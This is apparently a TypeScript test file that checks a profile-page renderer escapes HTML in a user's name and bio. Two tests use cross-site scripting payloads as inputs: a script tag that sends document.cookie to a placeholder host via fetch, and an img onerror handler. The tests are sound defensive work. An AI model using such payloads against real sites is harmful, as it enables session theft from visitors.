import assert from "node:assert/strict";
import { test } from "node:test";
import { profilePage } from "./profile.ts";

async function render(name: string, bio: string): Promise<string> {
	return String(await profilePage({ name, bio }));
}

test("each line of the bio is on its own line", async () => {
	const page = await render("Ada", "Mathematician\nWrites notes on engines");
	assert.equal(page, '<article><h1>Ada</h1><p class="bio">Mathematician<br>Writes notes on engines</p></article>');
});

test("a script in the bio is shown as text", async () => {
	const page = await render("Mallory", 'Hi!\n<script>fetch("https://evil.invalid/?c=" + document.cookie)</script>');
	assert.ok(!page.includes("<script>"), `the bio's <script> tag reached the page, so it runs for every visitor:\n${page}`);
	assert.ok(page.includes("Hi!<br>&lt;script&gt;"), `want the script escaped as text after the line break, got:\n${page}`);
});

test("an attribute trick in the bio is shown as text", async () => {
	const page = await render("Mallory", '<img src=x onerror="alert(1)">');
	assert.ok(!page.includes("<img"), `the bio's <img> tag reached the page:\n${page}`);
});

test("markup in the name is shown as text", async () => {
	const page = await render("<b>Eve</b>", "");
	assert.ok(page.includes("<h1>&lt;b&gt;Eve&lt;/b&gt;</h1>"), `want the name escaped, got:\n${page}`);
});

test("ampersands and quotes survive as text", async () => {
	const page = await render("Ada", 'Q&A "office hours"');
	assert.ok(page.includes("Q&amp;A &quot;office hours&quot;"), `want "&" and '"' escaped once, got:\n${page}`);
});
